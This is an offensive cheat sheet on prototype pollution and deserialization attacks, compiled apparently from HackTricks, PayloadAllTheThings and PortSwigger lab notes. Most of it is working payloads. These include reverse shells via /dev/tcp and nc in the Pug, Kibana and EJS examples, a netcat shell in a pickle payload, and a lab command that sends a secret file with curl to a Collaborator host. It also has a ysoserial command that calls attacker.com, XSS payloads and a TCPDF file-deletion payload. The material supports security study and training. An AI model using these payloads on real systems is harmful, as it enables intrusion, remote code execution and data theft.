# Prototype Pollution — Tips

62 tips, payloads and methodology notes.

## Basic Example

Changing `__qualname__` through an instance's class reference updates the class and its mutable base classes.

```python
class Company: pass class Developer(Company): pass class Entity(Developer): pass c = Company() d = Developer() e = Entity() print(c) #<__main__.Company object at 0x1043a72b0> print(d) #<__main__.Developer object at 0x1041d2b80> print(e) #<__main__.Entity object at 0x1041d2730> e.__class__.__qualname__ = 'Polluted_Entity' print(e) #<__main__.Polluted_Entity object at 0x1041d2730> e.__class__.__base__.__qualname__ = 'Polluted_Developer' e.__class__.__base__.__base__.__qualname__ = 'Polluted_Company' print(d) #<__main__.Polluted_Developer object at 0x1041d2b80> print(c) #<__main__.Polluted_Company object at 0x1043a72b0>
```

> Source: HackTricks

---

## Basic Vulnerability Example

A recursive merge can accept attacker-controlled mapping keys and write nested values through either item or attribute access.

```python
# Initial state class Employee: pass emp = Employee() print(vars(emp)) #{} # Vulenrable function def merge(src, dst): # Recursive merge function for k, v in src.items(): if hasattr(dst, '__getitem__'): if dst.get(k) and type(v) == dict: merge(v, dst.get(k)) else: dst[k] = v elif hasattr(dst, k) and type(v) == dict: merge(v, getattr(dst, k)) else: setattr(dst, k, v) USER_INPUT = { "name":"Ahemd", "age": 23, "manager":{ "name":"Sarah" } } merge(USER_INPUT, emp) print(vars(emp)) #{'name': 'Ahemd', 'age': 23, 'manager': {'name': 'Sarah'}}
```

> Source: HackTricks

---

## Gadget Examples

Creating class property default value to RCE (subprocess) A shared base class can supply a default attribute consumed by a sibling-class command gadget. ```python from os import popen class Employee: pass # Creating an empty class class HR(Employee): pass # Class inherits from Employee class class Recruiter(HR): pass # Class inherits from HR class class SystemAdmin(Employee): # Class inherits from Employee class def execute_command(self): command = self.custom_command if hasattr(self, 'custom_command') else 'echo Hello there' return f'[!] Executing: "{command}", output: "{popen(command).read().strip()}"' def merge(src, dst): # Recursive merge function for k, v in src.items(): if hasattr(dst, '__getitem__'): if dst.get(k) and type(v) == dict: merge(v, dst.get(k)) else: dst[k] = v elif hasattr(dst, k) and type(v) == dict: merge(v, getattr(dst, k)) else: setattr(dst, k, v) USER_INPUT = { "__class__":{ "__base__":{ "__base__":{ "custom_command": "whoami" } } } } recruiter_emp = Recruiter() system_admin_emp = SystemAdmin() print(system_admin_emp.execute_command()) #> [!] Executing: "echo Hello there", output: "Hello there" # Create default value for Employee.custom_command …
```

> Source: HackTricks

---

## AST Prototype Pollution in NodeJS

NodeJS extensively utilizes Abstract Syntax Trees (AST) in JavaScript for functionalities like template engines and TypeScript. This section explores the vulnerabilities related to prototype pollution in template engines, specifically Handlebars and Pug.

> Source: HackTricks

---

## Pug Vulnerability

Pug, another template engine, faces a similar risk of prototype pollution. Detailed information is available in the discussion on [AST Injection in Pug](https://po6ix.github.io/AST-Injection/#pug). Example of prototype pollution in Pug:

```python
import requests TARGET_URL = 'http://10.10.10.10:9090' # make pollution requests.post(TARGET_URL + '/vulnerable', json = { "__proto__.block": { "type": "Text", "line": "process.mainModule.require('child_process').execSync(`bash -c 'bash -i >& /dev/tcp/p6.is/3333 0>&1'`)" } }) # execute requests.get(TARGET_URL)
```

> Source: HackTricks

---

## CVE-2019–11358: Prototype pollution attack through jQuery $ .extend

[For further details check this article](https://itnext.io/prototype-pollution-attack-on-nodejs-applications-94a8582373e7) In jQuery, the `$ .extend` function can lead to prototype pollution if the deep copy feature is utilized improperly. This function is commonly used for cloning objects or merging properties from a default object. However, when misconfigured, properties intended for a new object can be assigned to the prototype instead. For instance:

```javascript
$.extend(true, {}, JSON.parse('{"__proto__": {"devMode": true}}')) console.log({}.devMode) // Outputs: true
```

This vulnerability, identified as CVE-2019–11358, illustrates how a deep copy can inadvertently modify the prototype, leading to potential security risks, such as unauthorized admin access if properties like `isAdmin` are checked without proper existence verification.

> Source: HackTricks

---

## Basic Example

A prototype pollution occurs due to a flaw in the application that allows overwriting properties on `Object.prototype`. This means that since most objects derive their properties from `Object.prototype` The easies example is to add a value to an **undefiner attribute of an object** that is going to be checked, like:

```javascript
if (user.admin) {
```

If the attribute **`admin` is undefined** it's possible to abuse a PP and set it to True with something like:

```javascript
Object.prototype.isAdmin = true let user = {} user.isAdmin // true
```

The mechanism behind this involves manipulating properties such that if an attacker has control over certain inputs, they can modify the prototype of all objects in the application. This manipulation typically involves setting the `__proto__` property, which, in JavaScript, is synonymous with directly modifying an object's prototype. The conditions under which this attack can be successfully executed, as outlined in a specific [study](https://github.com/HoLyVieR/prototype-pollution-nsec18/blob/master/paper/JavaScript_prototype_pollution_attack_in_NodeJS.pdf), include: - Performing a recursive merge. - Defining properties based on a path. - …

> Source: HackTricks

---

## Functions and Classes in JavaScript

In JavaScript, classes and functions are closely linked, with functions often serving as constructors for classes. Despite JavaScript's lack of native class support, constructors can emulate class behavior.

```javascript
// Run this in the developers tools console function Employee(name, position) { this.name = name this.position = position this.introduce = function () { return "My name is " + this.name + " and I work as a " + this.position + "." } } Employee.prototype var employee1 = new Employee("Generic Employee", "Developer") employee1.__proto__
```

> Source: HackTricks

---

## Prototypes in JavaScript

JavaScript allows the modification, addition, or deletion of prototype attributes at runtime. This flexibility enables the dynamic extension of class functionalities. Functions like `toString` and `valueOf` can be altered to change their behavior, demonstrating the adaptable nature of JavaScript's prototype system.

> Source: HackTricks

---

## Array elements pollution

Note that as you can pollute attributes of objects in JS, if you have access to pollute an array you can also **pollute values of the array** accessible **by indexes** (note that you cannot overwrite values, so you need to pollute indexes that are somehow used but not written).

```javascript
c = [1, 2] a = [] a.constructor.prototype[1] = "yolo" b = [] b[0] //undefined b[1] //"yolo" c[1] // 2 -- not
```

> Source: HackTricks

---

## From a class to Object.prototype

In an scenario where you can **pollute an specific object** and you need to **get to `Object.prototype`** you can search for it with something like the following code:

```javascript
// From https://blog.huli.tw/2022/05/02/en/intigriti-revenge-challenge-author-writeup/ // Search from "window" object for (let key of Object.getOwnPropertyNames(window)) { if (window[key]?.constructor.prototype === Object.prototype) { console.log(key) } } // Imagine that the original object was document.querySelector('a') // With this code you could find some attributes to get the object "window" from that one for (let key1 in document.querySelector("a")) { for (let key2 in document.querySelector("a")[key1]) { if (document.querySelector("a")[key1][key2] === window) { console.log(key1 + "." + key2) } } }
```

> Source: HackTricks

---

## Html elements pollution

When generating a HTML element via JS it's possible to **overwrite** the **`innerHTML`** attribute to make it write **arbitrary HTML code.** [Idea and example from this writeup](https://blog.huli.tw/2022/04/25/en/intigriti-0422-xss-challenge-author-writeup/).

```javascript
// Create element devSettings["root"] = document.createElement('main') // Pollute innerHTML settings[root][innerHTML]=<"svg onload=alert(1)>" // Pollute innerHTML of the ownerProperty to avoid overwrites of innerHTML killing the payload settings[root][ownerDocument][body][innerHTML]="<svg onload=alert(document.domain)>"
```

> Source: HackTricks

---

## Debugging where a property is used <a href="#id-5530" id="id-5530"></a>

```javascript
// Stop debugger where 'potentialGadget' property is accessed Object.defineProperty(Object.prototype, "potentialGadget", { __proto__: null, get() { console.trace() return "test" }, })
```

> Source: HackTricks

---

## Browser/API gadgets that are easy to miss

… me=<img src=x onerror=alert(1)>" fetch("/endpoint", { method: "POST" }) ``` Example `Object.defineProperty()` descriptor abuse: ```javascript Object.prototype.value = '<img src=x onerror=alert(1)>' const victim = {} Object.defineProperty(victim, "html", { configurable: false, writable: false, }) ``` When manually hunting gadgets, prioritize code that: - creates **empty objects/arrays** and then reads `obj[key]` / `arr[index]` - passes **option objects** into browser APIs - converts **forms**, **query strings**, or **web messages** into JSON and then merges them into state - checks only truthiness or type (for example `if (obj.html)` or `typeof arr[0] === "string"`) without verifying that the property is an **own property**
```

> Source: HackTricks

---

## Recent gadget hunting patterns from real targets

Recent client-side writeups and the latest gadget collections keep showing the same offensive pattern: first get a pollution source in a parser or form serializer, then pivot into a library method that accepts an **object argument** and iterates over attacker-controlled keys. In practice, methods such as `jQuery.attr({...})`, `$.get(...)`, `$.getScript(...)`, event helpers, analytics/tag-manager configuration objects, and sanitizer allow-lists remain good places to look. If a page includes a large third-party bundle, compare the loaded version against the payload corpus in BlackFan's repository before spending too much time reversing minified code.

> Source: HackTricks

---

## Allow Dots

There is an option in Express that allows you to **create objects from query string parameters**.\ You could definitely use it in a bug **chain** to exploit a **prototype pollution vulnerability**.

```json
{ "__proto__": { "allowDots": true } }
```

**`?foo.bar=baz` create an object in Node.**

> Source: HackTricks

---

## **OPTIONS Method**

With the following payload, it's possible to **hide a method from an OPTIONS response**:

```javascript
// Original response: POST,GET,HEAD // Payload: {"__proto__":{"head":true}} //New response: POST;GET
```

> Source: HackTricks

---

## **Status**

It's possible to change the **returned status code** using the following PP payload:

```json
{ "__proto__": { "status": 510 } }
```

> Source: HackTricks

---

## Error

When you assign to a prototype with a primitive such as a string, it produces a **no-op operation since the prototype has to be an object**. If you attempt to assign a prototype object to the `Object.prototype` itself, this will **throw an exception**. We can use these two behaviours to **detect if prototype pollution was successful**:

```javascript
;({}).__proto__.__proto__ = {}( //throws type exception {} ).__proto__.__proto__ = "x" //no-op does not throw exception
```

> Source: HackTricks

---

## Exposed Headers

The following gadget can make an affected server return the HTTP header **`Access-Control-Expose-Headers: foo`**:

```json
{ "__proto__": { "exposedHeaders": ["foo"] } }
```

It requires the **CORS module to be installed**.

> Source: HackTricks

---

## JSON spaces

The following prototype-pollution payload makes serialized JSON use an extra space without normally breaking functionality:

```json
{ "__proto__": { "json spaces": " " } }
```

The reflected JSON then looks like:

```json
{"foo": "bar"} -- Note the extra space
```

> Source: HackTricks

---

## Reflected Value

When an application includes an object in its response, creating an attribute with an **unusual name alongside `__proto__`** can be insightful. Specifically, if **only the unusual attribute is returned** in the response, this could indicate the application's vulnerability:

```json
{ "unusualName": "value", "__proto__": "test" }
```

Moreover, in scenarios where a library like Lodash is employed, setting a property both via prototype pollution (PP) and directly inside the object offers another diagnostic approach. If such a property is omitted from the response, it suggests that Lodash is verifying the existence of the property in the target object before merging:

```javascript
{"__proto__":{"a":"value1"},"a":"value2","b":"value3"} // If 'b' is the only property reflected, this indicates prototype pollution in Lodash
```

> Source: HackTricks

---

## Change JSON content-type to HTML

Consider an Express app that accepts JSON and reflects a JSON object:

```javascript
app.use(bodyParser.json({ type: "application/json" })) app.post("/", function (req, res) { _.merge({}, req.body) res.send(req.body) })
```

XSS is not normally possible when the response remains JSON. In affected Express versions/configurations, however, prototype pollution can make Express **serve an HTML response**. This gadget relies on the application using **`res.send(obj)`** and a body parser configured for the `application/json` content type.

```json
{ "__proto__": { "_body": true, "body": "<script>evil()" } }
```

By **polluting** **`body`** and **`_body`** properties, it's possible to cause **Express to serve up the HTML content type** and reflect the `_body` property, resulting in stored XSS.

> Source: HackTricks

---

## Render UTF-7 (historical)

The original research identified an Express gadget that could influence the response content type and request UTF-7. Treat it as version-dependent; modern browsers do not generally support UTF-7 HTML interpretation.

```json
{ "__proto__": { "content-type": "application/json; charset=utf-7" } }
```

> Source: HackTricks

---

## Prototype Pollution

> Prototype pollution is a type of vulnerability that occurs in JavaScript when properties of Object.prototype are modified. This is particularly risky because JavaScript objects are dynamic and we can add properties to them at any time. Also, almost all objects in JavaScript inherit from Object.prototype, making it a potential attack vector.

> Source: PayloadAllTheThings

---

## Prototype Pollution — Methodology

In JavaScript, prototypes are what allow objects to inherit features from other objects. If an attacker is able to add or modify properties of `Object.prototype`, they can essentially affect all objects that inherit from that prototype, potentially leading to various kinds of security risks.

```js
var myDog = new Dog();
```

```js
// Points to the function "Dog" myDog.constructor;
```

```js
// Points to the class definition of "Dog" myDog.constructor.prototype; myDog.__proto__; myDog["__proto__"];
```

> Source: PayloadAllTheThings

---

## Manual Testing

* ExpressJS: `{ "__proto__":{"parameterLimit":1}}` + 2 parameters in GET request, at least 1 must be reflected in the response. * ExpressJS: `{ "__proto__":{"ignoreQueryPrefix":true}}` + `??foo=bar` * ExpressJS: `{ "__proto__":{"allowDots":true}}` + `?foo.bar=baz` * Change the padding of a JSON response: `{ "__proto__":{"json spaces":" "}}` + `{"foo":"bar"}`, the server should return `{"foo": "bar"}` * Modify CORS header responses: `{ "__proto__":{"exposedHeaders":["foo"]}}`, the server should return the header `Access-Control-Expose-Headers`. * Change the status code: `{ "__proto__":{"status":510}}`

> Source: PayloadAllTheThings

---

## Prototype Pollution Gadgets

A "gadget" in the context of vulnerabilities typically refers to a piece of code or functionality that can be exploited or leveraged during an attack. When we talk about a "prototype pollution gadget," we're referring to a specific code path, function, or feature of an application that is susceptible to or can be exploited through a prototype pollution attack. Either create your own gadget using part of the source with [yeswehack/pp-finder](https://github.com/yeswehack/pp-finder), or try to use already discovered gadgets [yuske/server-side-prototype-pollution](https://github.com/yuske/server-side-prototype-pollution) / [BlackFan/client-side-prototype-pollution](https://github.com/BlackFan/client-side-prototype-pollution).

> Source: PayloadAllTheThings

---

## Prototype Pollution Payloads

```js
Object.__proto__["evilProperty"]="evilPayload" Object.__proto__.evilProperty="evilPayload" Object.constructor.prototype.evilProperty="evilPayload" Object.constructor["prototype"]["evilProperty"]="evilPayload" {"__proto__": {"evilProperty": "evilPayload"}} {"__proto__.name":"test"} x[__proto__][abaeead] = abaeead x.__proto__.edcbcab = edcbcab __proto__[eedffcb] = eedffcb __proto__.baaebfc = baaebfc ?__proto__[test]=test
```

> Source: PayloadAllTheThings

---

## Prototype Pollution via JSON Input

You can access the prototype of any object via the magic property `__proto__`. The `JSON.parse()` function in JavaScript is used to parse a JSON string and convert it into a JavaScript object. Typically it is a sink function where prototype pollution can happen.

```js
{ "__proto__": { "evilProperty": "evilPayload" } }
```

Asynchronous payload for NodeJS.

```js
{ "__proto__": { "argv0":"node", "shell":"node", "NODE_OPTIONS":"--inspect=payload\"\".oastify\"\".com" } }
```

Polluting the prototype via the `constructor` property instead.

```js
{ "constructor": { "prototype": { "foo": "bar", "json spaces": 10 } } }
```

> Source: PayloadAllTheThings

---

## Client-side Prototype Pollution — DOM XSS — Overview

Attacker pollutes Object.prototype via a vulnerable query string parser (deparam). A gadget property read by a browser API (URLSearchParams.value, script.src, etc.) is then used to load and execute arbitrary JavaScript.

---

## Client-side Prototype Pollution — DOM XSS — Tools

- puppeteer
- node
- curl (source recon only)

---

## Client-side Prototype Pollution — DOM XSS — Bypass techniques

- Object.defineProperty patch only protects the specific own property — other gadgets remain open
- Test gadgets in isolated fresh pages to avoid cross-pollution between tests
- Browser API gadgets (URLSearchParams.value, fetch init properties) bypass defineProperty entirely
- data: URI as script src works in Chromium for alert() execution

---

## Client-side Prototype Pollution — DOM XSS — Browser api gadgets

- {'property': 'value', 'api': 'URLSearchParams iteration', 'note': 'Entries read .value from prototype when not own property — becomes script src'}
- {'property': 'transport_url', 'api': 'custom config object', 'note': 'Direct gadget — blocked by defineProperty patch in some labs'}
- {'property': 'src', 'api': 'HTMLScriptElement', 'note': 'IDL attribute — does NOT inherit from Object.prototype, not viable'}
- {'property': 'url', 'api': 'fetch Request constructor', 'note': 'Redirects fetch target but does not execute JS directly'}

---

## Server-side Prototype Pollution (SSPP) — Node.js — Overview

Server merges user-supplied JSON into an object using a recursive merge (e.g. lodash.merge or custom). Injecting __proto__ or constructor.prototype keys pollutes Object.prototype on the Node.js server, affecting all objects in the process for the lifetime of the request (or permanently until restart).

---

## Server-side Prototype Pollution (SSPP) — Node.js — Tools

- python3 (urllib)
- Burp Suite Pro
- Burp Collaborator

---

## Server-side Prototype Pollution (SSPP) — Node.js — Detection gadgets

- {'property': 'json spaces', 'effect': 'Express res.json() indents output — detectable in-band, non-destructive', 'payload': '"__proto__": {"json spaces": 10}', 'notes': 'Best first-pass non-destructive gadget. Indent width change in any JSON response confirms SSPP.'}
- {'property': 'isAdmin', 'effect': 'Grants admin privileges to current session', 'payload': '"__proto__": {"isAdmin": true}'}

---

## Server-side Prototype Pollution (SSPP) — Node.js — Rce gadgets

- {'name': 'execArgv --eval (Lab 4)', 'payload': '"__proto__": {"execArgv": ["--eval", "<node_code>"]}', 'mechanism': 'Pollutes child_process spawn options — injected into Node.js child processes via --eval flag', 'notes': 'Code runs in child process only. Cannot read back output in-band. Good for blind RCE (file ops). Confirmed working in Lab 4.', 'caveat': 'Does NOT propagate parent Object.prototype changes to child. Child is isolated.'}
- {'name': 'shell:vim + input (Lab 5 — canonical PortSwigger gadget)', 'payload': '"__proto__": {"shell": "vim", "input": ":! <shell_cmd>\\n"}', 'mechanism': "Pollutes child_process spawn 'shell' option. Node calls: vim -c <original_cmd>. The 'input' option is piped to vim stdin. Vim executes :! as a shell command.", 'notes': 'Vim must be installed on target (common on Linux). Job will return success:false (vim exits non-zero) — this is EXPECTED and does NOT mean exploit failed. The OOB hit is the success signal.', 'exfil_command': 'cat /home/carlos/secret | base64 | curl -d @- https://COLLAB.oastify.com', 'confirmed': True}

---

## Server-side Prototype Pollution (SSPP) — Node.js — Filter bypass

- {'technique': 'constructor.prototype path', 'payload': '"constructor": {"prototype": {"isAdmin": true}}', 'use_when': '__proto__ key is sanitized/blocked'}

---

## Server-side Prototype Pollution (SSPP) — Node.js — Important notes

- Login POST must use Content-Type: application/json — form encoding returns 500
- Node app crashes on bad shell values (e.g. shell:true, shell:/nonexistent) — always restart /node-app/restart before retesting
- Job result success:false after shell:vim pollution is EXPECTED — vim exits non-zero. Check Collaborator, not job status.
- Lab Docker containers cannot reach interactsh oast.pro over HTTPS — use Burp Collaborator (oastify.com) only
- submitSolution endpoint uses application/x-www-form-urlencoded, NOT JSON
- After node restart, all prototype pollution is wiped — re-pollute before triggering

---

## Tools

* [yeswehack/pp-finder](https://github.com/yeswehack/pp-finder) - Help you find gadget for prototype pollution exploitation
* [yuske/silent-spring](https://github.com/yuske/silent-spring) - Prototype Pollution Leads to Remote Code Execution in Node.js
* [yuske/server-side-prototype-pollution](https://github.com/yuske/server-side-prototype-pollution) - Server-Side Prototype Pollution gadgets in Node.js core code and 3rd party NPM packages
* [BlackFan/client-side-prototype-pollution](https://github.com/BlackFan/client-side-prototype-pollution) - Prototype Pollution and useful Script Gadgets
* [portswigger/server-side-prototype-pollution](https://github.com/portswigger/server-side-prototype-pollution) - Burp Suite Extension detectiong Prototype Pollution vulnerabilities
* [msrkp/PPScan](https://github.com/msrkp/PPScan) - Client Side Prototype Pollution Scanner

---

## Methodology — Examples

* Imagine that an application uses an object to maintain configuration settings, like this:

    ```js
    let config = {
        isAdmin: false
    };
    ```

* An attacker might be able to add an `isAdmin` property to `Object.prototype`, like this:

    ```js
    Object.prototype.isAdmin = true;
    ```

---

## Methodology — Prototype Pollution in URL

Example of Prototype Pollution payloads found in the wild.

```ps1
https://victim.com/#a=b&__proto__[admin]=1
https://example.com/#__proto__[xxx]=alert(1)
http://server/servicedesk/customer/user/signup?__proto__.preventDefault.__proto__.handleObj.__proto__.delegateTarget=%3Cimg/src/onerror=alert(1)%3E
https://www.apple.com/shop/buy-watch/apple-watch?__proto__[src]=image&__proto__[onerror]=alert(1)
https://www.apple.com/shop/buy-watch/apple-watch?a[constructor][prototype]=image&a[constructor][prototype][onerror]=alert(1)
```

---

## Methodology — Prototype Pollution Exploitation

Depending if the prototype pollution is executed client (CSPP) or server side (SSPP), the impact will vary.

* Remote Command Execution: [RCE in Kibana (CVE-2019-7609)](https://web.archive.org/web/20191031042307/https://research.securitum.com/prototype-pollution-rce-kibana-cve-2019-7609/)

    ```js
    .es(*).props(label.__proto__.env.AAAA='require("child_process").exec("bash -i >& /dev/tcp/192.168.0.136/12345 0>&1");process.exit()//')
    .props(label.__proto__.env.NODE_OPTIONS='--require /proc/self/environ')
    ```

* Remote Command Execution: [RCE using EJS gadgets](https://web.archive.org/web/20230309172121/https://mizu.re/post/ejs-server-side-prototype-pollution-gadgets-to-rce)

    ```js
    {
        "__proto__": {
            "client": 1,
            "escapeFunction": "JSON.stringify; process.mainModule.require('child_process').exec('id | nc localhost 4444')"
        }
    }
    ```

* Reflected XSS: [Reflected XSS on www.hackerone.com via Wistia embed code - #986386](https://web.archive.org/web/20200928082422/https://hackerone.com/reports/986386)
* Client-side bypass: [Prototype pollution – and bypassing client-side HTML sanitizers](https://web.archive.org/web/20200908002825/https://research.securitum.com/prototype-pollution-and-bypassing-client-side-html-sanitizers/)
* Denial of Service

---

## Methodology — Prototype Pollution Payloads

```js
Object.__proto__["evilProperty"]="evilPayload"
Object.__proto__.evilProperty="evilPayload"
Object.constructor.prototype.evilProperty="evilPayload"
Object.constructor["prototype"]["evilProperty"]="evilPayload"
{"__proto__": {"evilProperty": "evilPayload"}}
{"__proto__.name":"test"}
x[__proto__][abaeead] = abaeead
x.__proto__.edcbcab = edcbcab
__proto__[eedffcb] = eedffcb
__proto__.baaebfc = baaebfc
?__proto__[test]=test
```

---

## PHP — PHPGGC (ysoserial for PHP)

[**PHPGGC**](https://github.com/ambionics/phpggc) can help you generating payloads to abuse PHP deserializations.\
Note than in several cases you **won't be able to find a way to abuse a deserialization in the source code** of the application but you may be able to **abuse the code of external PHP extensions.**\
So, if you can, check the `phpinfo()` of the server and **search on the internet** (an even on the **gadgets** of **PHPGGC**) some possible gadget you could abuse.

---

## Python — **Pickle**

When the object gets unpickle, the function \_\_\_reduce\_\_\_ will be executed.\
When exploited, server could return an error.

```python
import pickle, os, base64
class P(object):
    def __reduce__(self):
        return (os.system,("netcat -c '/bin/bash -i' -l -p 1234 ",))
print(base64.b64encode(pickle.dumps(P())))
```

Before checking the bypass technique, try using `print(base64.b64encode(pickle.dumps(P(),2)))` to generate an object that is compatible with python2 if you're running python3.

For more information about escaping from **pickle jails** check:

---

## NodeJS — [**serialize-javascript**](https://www.npmjs.com/package/serialize-javascript)

The **serialize-javascript** package is designed exclusively for serialization purposes, lacking any built-in deserialization capabilities. Users are responsible for implementing their own method for deserialization. A direct use of `eval` is suggested by the official example for deserializing serialized data:

```javascript
function deserialize(serializedJavascript) {
  return eval("(" + serializedJavascript + ")")
}
```

If this function is used to deserialize objects you can **easily exploit it**:

```javascript
var serialize = require("serialize-javascript")
//Serialization
var test = serialize(function () {
  return "Hello world!"
})
console.log(test) //function() { return "Hello world!" }

//Deserialization
var test =
  "function(){ require('child_process').exec('ls /', function(error, stdout, stderr) { console.log(stdout) }); }()"
deserialize(test)
```

The same research also discusses why implementing deserialization with `eval` makes this otherwise serialization-only library exploitable.

---

## Filter by the arguments requirements — Ruby _json pollution

When sending in a body some values not hashabled like an array they will be added into a new key called `_json`. However, It’s possible for an attacker to also set in the body a value called `_json` with the arbitrary values he wishes. Then, If the backend for example checks the veracity of a parameter but then also uses the `_json` parameter to perform some action, an authorisation bypass could be performed.

Check more information in the [Ruby _json pollution page](ruby-_json-pollution.md).

---

## Detection and research workflow

* `ysoserial` remains the baseline for gadget validation and quick RCE/URLDNS probes.
* `marshalsec` is still useful when the sink pivots into JNDI/LDAP/RMI territory.
* `GadgetInspector` is useful when you have the target jars and need to look for application-specific gadget chains.
* Java 17 added the `jdk.Deserialization` Flight Recorder event, which is useful for seeing where `ObjectInputStream` is actually used and whether filters are being applied.

---

## When is the secret enough?

In practice, “knowing the secret” usually means you obtained the values from a leaked `web.config`, `machine.config`, registry/host access, another node in the same web farm, or from a **publicly disclosed / hardcoded `machineKey`**.

The minimum material you need depends on the framework mode:

- **.NET < 4.5**:
  - If encryption is **not** enforced, the **`validationKey`** and validation algorithm are enough.
  - Even if `ViewStateEncryptionMode="Always"` is configured, older versions still accept an **unencrypted** ViewState if `__VIEWSTATEENCRYPTED` is removed from the request.
- **.NET >= 4.5** / `compatibilityMode="Framework45"`:
  - You usually need **both** the `validationKey` and the `decryptionKey`, plus their algorithms.
  - The payload also depends on the target **page path** and **application path**.

---

## Quick triage checklist

Before generating the payload, collect:

- `__VIEWSTATE`
- `__VIEWSTATEGENERATOR` if present
- Target page path (for example `/dir/app/page.aspx`)
- IIS application path / virtual root (for example `/app/`)
- Validation algorithm + `validationKey`
- Decryption algorithm + `decryptionKey` if the target uses modern ViewState protection
- `ViewStateUserKey` if the application salts ViewState per user / session

If you only know the keys but not the exact gadget to use, check the nearby [.NET gadget page](basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md).

---

## Forging the payload with ysoserial.net — Legacy targets (.NET 4.0 and below)

When the target uses the **legacy** signing logic, `ysoserial.net` can use either:

- `--generator=<__VIEWSTATEGENERATOR>` if the page exposes that value, or
- `--path` + `--apppath` if you know the IIS application root.

Example using the exposed generator value:

```bash
ysoserial.exe -p ViewState -g TypeConfuseDelegate \
  -c "cmd /c whoami" \
  --generator=CA0B0334 \
  --islegacy \
  --validationalg="SHA1" \
  --validationkey="<VALIDATION_KEY>"
```

If the page is configured with `ViewStateEncryptionMode="Always"` but runs on **.NET < 4.5**, remove `__VIEWSTATEENCRYPTED` from the request and send an **unencrypted but correctly signed** payload.

If you need the request to still **look encrypted** on a legacy target, recent `ysoserial.net` builds also expose `--isencrypted`, which wraps the legacy payload instead of relying only on the `__VIEWSTATEENCRYPTED` removal trick.

---

## Test Cases — Test Case: 1 – EnableViewStateMac=false and viewStateEncryptionMode=false

It is also possible to disable the ViewStateMAC completely by setting the `AspNetEnforceViewStateMac` registry key to zero in:

```
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\.NETFramework\v{VersionHere}
```

**Identifying ViewState Attributes**

You can try to identify if ViewState is MAC protected by capturing a request containing this parameter with BurpSuite. If Mac is not used to protect the parameter you can exploit it using [**YSoSerial.Net**](https://github.com/pwntester/ysoserial.net)

```
ysoserial.exe -o base64 -g TypeConfuseDelegate -f ObjectStateFormatter -c "powershell.exe Invoke-WebRequest -Uri http://attacker.com/$env:UserName"
```

---

## Test Cases — Test case 1.5 – Like Test case 1 but the ViewState hidden field isn't sent by the server

Developers can **remove ViewState** from the **server response** (the user won't receive this hidden field).\
One may assume that if **ViewState** is **not present**, their implementation is **secure** from any potential vulnerabilities arising with ViewState deserialization.\
However, that is not the case. If we **add ViewState parameter** to the request body and send our serialized payload created using ysoserial, we will still be able to achieve **code execution** as shown in **Case 1**.

---

## Threat model

- Attacker can reach an HTTP endpoint that eventually processes an attacker-supplied byte[] intended to be a serialized SignedObject.
- The code uses a validating wrapper (e.g., Apache Commons IO ValidatingObjectInputStream or a custom adapter) to constrain the outermost type to SignedObject (or byte[]).
- The inner object returned by SignedObject.getObject() is where gadget chains can trigger (e.g., CommonsBeanutils1), but only after a signature verification gate.

---

## Pre-auth reachability via error-handling flows

Even when a deserialization endpoint appears to require authentication or a session-bound token, error-handling code can inadvertently mint and attach the token to an unauthenticated session.

Example reachability chain (GoAnywhere MFT):
- Target servlet: /goanywhere/lic/accept/<GUID> requires a session-bound license request token.
- Error path: hitting /goanywhere/license/Unlicensed.xhtml with trailing junk and invalid JSF state triggers AdminErrorHandlerServlet, which does:
  - SessionUtilities.generateLicenseRequestToken(session)
  - Redirects to vendor license server with a signed license request in bundle=<...>
- The bundle can be decrypted offline (hard-coded keys) to recover the GUID. Keep the same session cookie and POST to /goanywhere/lic/accept/<GUID> with attacker-controlled bundle bytes, reaching the SignedObject sink pre-auth.

Proof-of-reachability (impact-less) probe:

```http
GET /goanywhere/license/Unlicensed.xhtml/x?javax.faces.ViewState=x&GARequestAction=activate HTTP/1.1
Host: <target>
```

- Unpatched: 302 Location header to https://my.goanywhere.com/lic/request?bundle=... and Set-Cookie: ASESSIONID=...
- Patched: redirect without bundle (no token generation).

---

## Synthesizers that grant gadget primitives

| Synthesizer | Attacker-controlled behaviour |
|-------------|--------------------------------|
| **CollectionSynth (`clctn`)** | Instantiates `new $meta['class']($value)` after rehydrating each child. Any class with an array constructor can be created, and each item may itself be a synthetic tuple.
| **FormObjectSynth (`form`)** | Calls `new $meta['class']($component, $path)`, then assigns every public property from attacker-controlled children via `$hydrateChild`. Constructors that accept two loosely typed parameters (or default args) are enough to reach arbitrary public properties.
| **ModelSynth (`mdl`)** | When `key` is absent from meta it executes `return new $class;` allowing zero-argument instantiation of any class under attacker control.

Because synths invoke `$hydrateChild` on every nested element, arbitrary gadget graphs can be built by stacking tuples recursively.

---

## TCPDF `__destruct` POP chain for arbitrary file deletion

When a real `TCPDF` instance is garbage-collected it calls `_destroy(true)`, iterates over `$this->imagekeys`, and `unlink()`s anything that looks like a cache file under `K_PATH_CACHE`. If an application performs `unserialize($user_data)` while the `TCPDF` class is loaded (e.g. it expects an array with an `html` key), you can supply a serialized object that sets:

- `file_id` to any integer that is not present in `self::$cleaned_ids` (e.g. `-1`).
- `imagekeys` to paths that begin with `K_PATH_CACHE` or that can be made to look like it (e.g. `/tmp/../tmp/do_not_delete_this_file.txt` when `K_PATH_CACHE` is `/tmp/`).

Example payload hitting an unsafe `unserialize($_GET['p']); $pdf->writeHTML($payload['html']);` flow:

```text
a:1:{s:4:"html";O:5:"TCPDF":2:{s:7:"file_id";i:-1;s:9:"imagekeys";a:1:{i:0;s:39:"/tmp/../tmp/do_not_delete_this_file.txt";}}}
```

The file is deleted as soon as the object falls out of scope. TCPDF 6.9.3 tightened the check to only remove paths with the `__tcpdf_<file_id>_` prefix inside `K_PATH_CACHE` and introduced `_unlink()` to block non-`file://` schemes, so older `Producer` versions are prime targets.

---

## YAML Deserialization — Loader behaviour quick reference

| API | Behaviour | Offensive note |
| --- | --- | --- |
| `yaml.safe_load()` / `SafeLoader` | Only standard YAML types by default | Still review app-defined custom constructors/tags |
| `yaml.full_load()` / `FullLoader` | Rejects Python object tags in modern PyYAML | **PyYAML < 5.4** had `FullLoader` bypasses |
| `yaml.unsafe_load()` / `UnsafeLoader` / `Loader` | Reconstructs Python objects/functions | Treat it as an RCE sink |

Class object deserialization example:

```python
import yaml

data = '!!python/object/apply:builtins.range [1, 10, 1]'

print(yaml.safe_load(data))    # ConstructorError
print(yaml.full_load(data))    # ConstructorError in modern PyYAML
print(yaml.unsafe_load(data))  # range(1, 10)
```

